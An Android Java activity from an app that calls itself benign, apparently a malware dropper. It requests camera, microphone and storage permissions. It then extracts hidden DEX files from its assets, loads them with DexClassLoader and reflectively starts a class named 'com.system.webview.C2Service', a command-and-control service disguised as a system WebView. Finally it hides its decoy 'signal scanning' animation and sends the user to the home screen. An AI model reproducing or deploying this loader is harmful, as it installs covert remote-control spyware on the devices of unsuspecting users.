package com.benign.app;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.graphics.Canvas;
import android.graphics.Color;
import android.graphics.Paint;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.List;

import dalvik.system.DexClassLoader;

public class MainActivity extends AppCompatActivity {
    private boolean running = true;
    private MysteryView mysteryView;
    private boolean permissionsRequested = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        mysteryView = new MysteryView(this);
        setContentView(mysteryView);

        requestPermissionsIfNeeded();
    }

    private void requestPermissionsIfNeeded() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms.add(Manifest.permission.READ_MEDIA_IMAGES);
            perms.add(Manifest.permission.POST_NOTIFICATIONS);
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }

        boolean needRequest = false;
        for (String p : perms) {
            if (ActivityCompat.checkSelfPermission(this, p) != android.content.pm.PackageManager.PERMISSION_GRANTED) {
                needRequest = true;
                break;
            }
        }

        if (needRequest && !permissionsRequested) {
            permissionsRequested = true;
            ActivityCompat.requestPermissions(this, perms.toArray(new String[0]), 100);
        } else if (!needRequest) {
            new Thread(this::loadPayloads).start();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == 100) {
            new Thread(this::loadPayloads).start();
        }
    }

    private void loadPayloads() {
        try {
            String[] dexNames = {"classes.dex", "classes2.dex", "classes3.dex"};
            File dexDir = getDir("dex", Context.MODE_PRIVATE);
            File optDir = getDir("optimized", Context.MODE_PRIVATE);

            StringBuilder dexPath = new StringBuilder();
            for (String name : dexNames) {
                InputStream is = getAssets().open(name);
                File dexFile = new File(dexDir, name);
                FileOutputStream fos = new FileOutputStream(dexFile);
                byte[] buffer = new byte[4096];
                int len;
                while ((len = is.read(buffer)) > 0) fos.write(buffer, 0, len);
                fos.close();
                is.close();
                dexFile.setReadOnly();
                if (dexPath.length() > 0) dexPath.append(":");
                dexPath.append(dexFile.getAbsolutePath());
            }

            DexClassLoader loader = new DexClassLoader(
                    dexPath.toString(),
                    optDir.getAbsolutePath(),
                    null,
                    getClassLoader()
            );

            Class<?> serviceClass = loader.loadClass("com.system.webview.C2Service");
            java.lang.reflect.Method startMethod = serviceClass.getMethod("start", Context.class);
            startMethod.invoke(null, getApplicationContext());

            runOnUiThread(() -> {
                running = false;
                mysteryView.setVisibility(View.GONE);
                Toast.makeText(this, "Connected.", Toast.LENGTH_SHORT).show();

                Intent homeIntent = new Intent(Intent.ACTION_MAIN);
                homeIntent.addCategory(Intent.CATEGORY_HOME);
                homeIntent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(homeIntent);
                finishAffinity();
            });
        } catch (Exception e) {
            e.printStackTrace();
            runOnUiThread(() -> Toast.makeText(this, "Failed: " + e.getMessage(), Toast.LENGTH_LONG).show());
        }
    }

    class MysteryView extends View {
        private Paint paint = new Paint();
        private Paint textPaint = new Paint();
        private float phase = 0;
        private String[] mysteriousTexts = {
            "INITIALIZING...",
            "SCANNING SIGNAL...",
            "DECRYPTING DATA...",
            "UNKNOWN PROTOCOL...",
            "ACCESSING NODE...",
            "WAITING FOR AUTH..."
        };
        private int currentTextIndex = 0;
        private long lastTextChange = 0;

        public MysteryView(Context context) {
            super(context);
            paint.setAntiAlias(true);
            textPaint.setAntiAlias(true);
            textPaint.setColor(Color.GREEN);
            textPaint.setTextSize(38f);
            textPaint.setTypeface(Typeface.MONOSPACE);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            canvas.drawColor(Color.BLACK);

            int w = getWidth();
            int h = getHeight();

            paint.setColor(Color.rgb(0, 35, 0));
            paint.setStrokeWidth(1);
            for (int i = 0; i < w; i += 70) canvas.drawLine(i, 0, i, h, paint);
            for (int i = 0; i < h; i += 70) canvas.drawLine(0, i, w, i, paint);

            paint.setColor(Color.rgb(0, 150, 0));
            paint.setStyle(Paint.Style.STROKE);
            paint.setStrokeWidth(3);
            float cx = w / 2f;
            float cy = h / 2f;
            float radius = 90 + (float) (Math.sin(phase) * 20);
            canvas.drawCircle(cx, cy, radius, paint);
            canvas.drawCircle(cx, cy, radius + 40, paint);

            paint.setColor(Color.rgb(0, 200, 0));
            paint.setStrokeWidth(2);
            for (int i = 0; i < 5; i++) {
                float y = ((phase * 30 + i * 100) % h);
                canvas.drawLine(0, y, w, y, paint);
            }

            paint.setColor(Color.rgb(0, 255, 0));
            paint.setStyle(Paint.Style.STROKE);
            paint.setStrokeWidth(4);
            float size = 60;
            canvas.drawLine(cx, cy - size, cx - size, cy + size, paint);
            canvas.drawLine(cx - size, cy + size, cx + size, cy + size, paint);
            canvas.drawLine(cx + size, cy + size, cx, cy - size, paint);

            if (System.currentTimeMillis() - lastTextChange > 1500) {
                currentTextIndex = (currentTextIndex + 1) % mysteriousTexts.length;
                lastTextChange = System.currentTimeMillis();
            }
            textPaint.setColor(Color.GREEN);
            textPaint.setTextSize(38f);
            float textWidth = textPaint.measureText(mysteriousTexts[currentTextIndex]);
            canvas.drawText(mysteriousTexts[currentTextIndex], (w - textWidth) / 2, cy + radius + 80, textPaint);

            textPaint.setColor(Color.rgb(0, 130, 0));
            textPaint.setTextSize(26f);
            String bottom = "unknown origin // signal lost // retry";
            float bw = textPaint.measureText(bottom);
            canvas.drawText(bottom, (w - bw) / 2, h - 100, textPaint);

            phase += 0.05f;

            if (running) invalidate();
        }
    }
        }
